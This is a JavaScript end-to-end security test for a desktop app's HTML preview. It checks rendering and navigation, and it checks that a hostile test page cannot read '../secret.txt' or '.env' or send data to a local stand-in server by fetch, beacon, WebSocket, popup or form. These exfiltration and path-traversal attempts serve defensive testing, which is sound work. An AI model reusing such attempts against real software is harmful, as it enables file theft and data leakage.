// @ts-check
/**
 * Checks, in the built app, what the preview in a browser cannot say of HTML pages: that
 * the core serves them whole with what is beside them, that a report of many megabytes is
 * used in moments, and that a page that wants more than its own reaches no command of the
 * app, no other file and no network.
 *
 * The app is started by this script, with settings of its own, on a folder it makes. With
 * `VEKTORA_REPORT` an HTML report of the person is opened too: it is only read.
 *
 *   VEKTORA_EXE=<vektora.exe> PLAYWRIGHT_CORE=<path to playwright-core> \
 *     [VEKTORA_REPORT=<report.html>] node e2e/pages-real-check.mjs [--shots <dir>]
 */
import { execFileSync, spawn } from 'node:child_process';
import {
	copyFileSync,
	existsSync,
	mkdirSync,
	mkdtempSync,
	rmSync,
	writeFileSync,
} from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { basename, dirname, join } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { attacks } from './hostile.lib.mjs';

const corePath = process.env.PLAYWRIGHT_CORE;
const { chromium } = await import(
	corePath
		? pathToFileURL(join(corePath, 'index.mjs')).href
		: 'playwright-core'
);

const exe = process.env.VEKTORA_EXE;
const report = process.env.VEKTORA_REPORT;
const port = Number(process.env.VEKTORA_CDP_PORT ?? 9392);
const shotsFlag = process.argv.indexOf('--shots');
const shots = shotsFlag === -1 ? null : process.argv[shotsFlag + 1];

if (!exe) throw new Error('VEKTORA_EXE says which app is checked');
if (shots) mkdirSync(shots, { recursive: true });

const sleep = (ms) => new Promise((done) => setTimeout(done, ms));
const FONT = fileURLToPath(
	new URL(
		'../node_modules/@fontsource-variable/inter/files/inter-cyrillic-ext-opsz-normal.woff2',
		import.meta.url,
	),
);
const results = [];
const check = async (name, run) => {
	try {
		results.push({ name, ok: true, ...(await run()) });
	} catch (error) {
		results.push({
			error: String(error).split('\n').slice(0, 3).join(' '),
			name,
			ok: false,
		});
	}
};
const expect = (condition, message) => {
	if (!condition) throw new Error(message);
};

// a server on this machine: what a page would send reaches it if it is let out
const reached = [];
const outside = createServer((request, response) => {
	reached.push(request.url);
	response.setHeader('Access-Control-Allow-Origin', '*');
	response.setHeader('Content-Type', 'text/html');
	response.end(
		`<h1>Out</h1><script>fetch('/ran?' + encodeURIComponent(document.referrer))</script>`,
	);
});

await new Promise((done) =>
	outside.listen(0, '127.0.0.1', () => done(undefined)),
);

const { port: outsidePort } = /** @type {import('node:net').AddressInfo} */ (
	outside.address()
);
const away = `http://127.0.0.1:${outsidePort}`;
const root = mkdtempSync(join(tmpdir(), 'vektora-pages-'));
const folder = join(root, 'site');
const configDir = join(root, 'config');

mkdirSync(join(folder, 'inner'), { recursive: true });
mkdirSync(configDir);
writeFileSync(join(root, 'secret.txt'), 'outside the folder');
writeFileSync(join(folder, '.env'), 'KEY=hidden');
writeFileSync(join(folder, 'data.json'), '{"a":1}');
writeFileSync(join(folder, 'look.css'), 'h1{color:rgb(39,147,62)}');
writeFileSync(join(folder, 'notes.md'), '# Notes of the site\n');
writeFileSync(
	join(folder, 'inner', 'index.html'),
	'<!doctype html><title>Inner</title><h1>Inner page</h1>',
);
writeFileSync(
	join(folder, 'start.html'),
	`<!doctype html><meta charset="utf-8"><title>Start</title><link rel="stylesheet" href="look.css">
<h1>Inicio ñ</h1><a href="#/part">Part</a> <a href="inner/">Inner</a> <a href="notes.md">Notes</a>
<script>addEventListener('hashchange', () => { document.querySelector('h1').textContent = 'At ' + location.hash; });</script>`,
);
writeFileSync(
	join(folder, 'hostile.html'),
	`<!doctype html><title>Hostile</title><h1>Hostile</h1><script>
window.more = async (attempt, read, viaFrame) => {
	await attempt('sibling', () => read('data.json'));
	await attempt('up', () => read('../secret.txt'));
	await attempt('encoded', () => read('%2e%2e/secret.txt'));
	await attempt('env', () => viaFrame('.env'));
	await attempt('web', () => read('${away}/fetch'));
	await attempt('image', () => new Promise((yes, no) => { const image = new Image(); image.onload = yes; image.onerror = no; image.src = '${away}/image'; }));
	await attempt('beacon', async () => { if (!navigator.sendBeacon('${away}/beacon', 'x')) throw new Error('no'); throw new Error('sent'); });
	await attempt('socket', () => new Promise((yes, no) => { const socket = new WebSocket('${away.replace('http', 'ws')}/socket'); socket.onopen = yes; socket.onerror = no; }));
	await attempt('popup', async () => { if (!open('${away}/popup')) throw new Error('no'); });
	await attempt('form', async () => { const form = document.createElement('form'); form.action = '${away}/form'; form.method = 'post'; document.body.append(form); form.submit(); throw new Error('sent'); });
};
</script><script>${attacks({
		away,
		made: join(folder, 'made.txt'),
		secret: join(root, 'secret.txt'),
	})}</script>`,
);
// one that goes on to a server of this machine, that has no policy for it
writeFileSync(
	join(folder, 'leaves.html'),
	`<!doctype html><h1>Leaving</h1><script>setTimeout(() => location.assign('${away}/away'), 300)</script>`,
);
copyFileSync(FONT, join(folder, 'own.woff2'));
writeFileSync(join(folder, 'part.js'), 'export const name = "a module";');
writeFileSync(
	join(folder, 'modules.js'),
	'import { name } from "./part.js"; document.querySelector("h1").textContent = "It is " + name;',
);
writeFileSync(
	join(folder, 'modern.html'),
	`<!doctype html><title>Modern</title><style>@font-face{font-family:Own;src:url(own.woff2)}h1{font-family:Own}</style>
<h1>Nothing</h1><p id="font"></p><script type="module" src="modules.js"></script>
<script>document.fonts.load('20px Own').then((all) => { document.querySelector('#font').textContent = 'fonts ' + all.length; }, () => { document.querySelector('#font').textContent = 'no fonts'; });</script>`,
);
writeFileSync(
	join(configDir, 'config.json'),
	JSON.stringify({ window: { railOffered: true } }),
);

const app = spawn(exe, [report ? dirname(report) : folder], {
	env: {
		...process.env,
		// the theme of the app is written in the folder of Claude: not in the one of the person
		CLAUDE_CONFIG_DIR: join(configDir, 'claude'),
		VEKTORA_CONFIG_DIR: configDir,
		WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS: `--remote-debugging-port=${port}`,
	},
	stdio: 'ignore',
});
let browser;

try {
	for (let tries = 0; !browser; tries += 1)
		try {
			browser = await chromium.connectOverCDP(`http://127.0.0.1:${port}`);
		} catch (error) {
			if (tries > 40) throw error;

			await sleep(500);
		}

	const page = browser
		.contexts()
		.flatMap((context) => context.pages())
		.find((candidate) => !candidate.url().startsWith('devtools://'));
	const shot = async (name) => {
		if (shots) await page.screenshot({ path: join(shots, `${name}.png`) });
	};
	const frame = page.frameLocator('[data-page-view] iframe[data-html-page]');
	const button = (name) =>
		page
			.locator('[data-viewer-bar]')
			.getByRole('button', { exact: true, name });
	/** Opens a file by its path, as a link of another document would. */
	const open = async (path) => {
		await page.keyboard.press('Control+P');

		const field = page.getByRole('combobox', { name: 'Search' });

		await field.fill(path);
		await page
			.getByRole('option', { name: basename(path) })
			.first()
			.waitFor();
		await page.keyboard.press('Enter');
	};

	page.setDefaultTimeout(20_000);
	await page.getByRole('tab').first().waitFor();
	await sleep(2500);

	if (report)
		await check(
			'a report of many megabytes is used in moments',
			async () => {
				await open(basename(report));
				const started = Date.now();

				await frame.locator('body').waitFor();
				await frame
					.locator('a[href^="#/"]:visible')
					.first()
					.waitFor({ timeout: 30_000 });
				const usable = Date.now() - started;
				const times = [];
				const links = await frame
					.locator('a[href^="#/"]:visible')
					.evaluateAll((all) => [
						...new Set(
							all.map((link) => link.getAttribute('href')),
						),
					]);

				await shot('1-report');
				for (const href of links.slice(1, 4)) {
					const at = Date.now();

					await frame
						.locator(`a[href="${href}"]:visible`)
						.first()
						.click();
					await page.waitForFunction(() => true);
					await frame.locator('body').evaluate(
						(_, wanted) =>
							new Promise((done, no) => {
								const by = Date.now() + 5000;
								const look = () =>
									location.hash === wanted
										? requestAnimationFrame(done)
										: Date.now() > by
											? no(
													new Error(
														`it is at ${location.hash}`,
													),
												)
											: setTimeout(look, 20);

								look();
							}),
						href,
					);
					times.push(Date.now() - at);
				}
				await shot('2-report-part');
				await button('Back').click();
				await button('Back').click();
				await button('Forward').click();
				await shot('3-report-back');

				const relative = frame
					.locator(
						'a[href$=".html"]:visible, a[href*=".html#"]:visible',
					)
					.first();
				let other = null;

				if (await relative.count()) {
					await relative.click();
					await sleep(1500);
					other = await frame
						.locator('body')
						.evaluate(() => document.title);
					await shot('4-report-other');
				}
				expect(usable < 4000, `it took ${usable} ms`);

				return { links: links.length, other, times, usable };
			},
		);
	else {
		await check('a page is shown with what is beside it', async () => {
			await open('start.html');
			await frame.getByRole('heading', { name: 'Inicio ñ' }).waitFor();
			expect(
				(await frame
					.locator('h1')
					.evaluate((node) => getComputedStyle(node).color)) ===
					'rgb(39, 147, 62)',
				'its styles are missing',
			);
			await shot('1-start');
		});
		await check('its links lead on, and back is there', async () => {
			await frame.getByRole('link', { name: 'Part' }).click();
			await frame.getByRole('heading', { name: 'At #/part' }).waitFor();
			await frame.getByRole('link', { name: 'Inner' }).click();
			await frame.getByRole('heading', { name: 'Inner page' }).waitFor();
			await button('Back').click();
			await frame.getByRole('link', { name: 'Notes' }).click();
			await page
				.getByRole('heading', { name: 'Notes of the site' })
				.waitFor();
			await button('Back').click();
			await frame.getByRole('link', { name: 'Notes' }).waitFor();
		});
		await check(
			'a file that is written is shown as it is now',
			async () => {
				writeFileSync(
					join(folder, 'start.html'),
					'<!doctype html><h1>Written now</h1>',
				);
				await frame
					.getByRole('heading', { name: 'Written now' })
					.waitFor();
			},
		);
		await check('a page reaches nothing but its own', async () => {
			await open('hostile.html');
			await frame.locator('body[data-said]').waitFor({ timeout: 60_000 });
			await shot('2-hostile');

			const { hasKey, ...said } = JSON.parse(
				await frame.locator('body').getAttribute('data-said'),
			);
			const got = Object.entries(said).filter(
				([, answer]) => answer !== 'refused',
			);

			await sleep(500);
			expect(got.length === 0, JSON.stringify({ got, hasKey }));
			expect(
				!existsSync(join(folder, 'made.txt')),
				'a command of the app was run',
			);
			expect(reached.length === 0, `it went out: ${reached.join()}`);

			return { hasKey, tried: Object.keys(said).length };
		});
		await check('what it tried does work for the app itself', async () => {
			// or it would be refused for being wrong, and not for who asks
			await page.evaluate(
				(path) =>
					globalThis.__TAURI_INTERNALS__.invoke('fs_create', {
						isDir: false,
						path,
					}),
				join(folder, 'made.txt'),
			);
			expect(existsSync(join(folder, 'made.txt')), 'it made nothing');
		});
		await check(
			'a page with modules and fonts of its own has them',
			async () => {
				await open('modern.html');
				await frame
					.getByRole('heading', { name: 'It is a module' })
					.waitFor();
				await frame.getByText('fonts 1', { exact: true }).waitFor();
			},
		);
		await check(
			'one that goes on to a server of this machine runs nothing',
			async () => {
				await open('leaves.html');
				await sleep(2500);
				await shot('3-left');
				// to go there asks for it once; what comes back is not a page any more
				expect(
					!reached.some((url) => url.startsWith('/ran')),
					`it was run: ${reached.join()}`,
				);

				return { reached: [...reached] };
			},
		);
	}
} finally {
	await browser?.close().catch(() => undefined);
	outside.close();
	try {
		execFileSync('taskkill', ['/pid', String(app.pid), '/t', '/f'], {
			stdio: 'ignore',
		});
	} catch {
		// it had ended already
	}
	await sleep(1500);
	rmSync(root, {
		force: true,
		maxRetries: 10,
		recursive: true,
		retryDelay: 400,
	});
}

const failed = results.filter(({ ok }) => !ok).length;

console.log(JSON.stringify({ failed, results }, null, 2));
process.exit(failed > 0 ? 1 : 0);
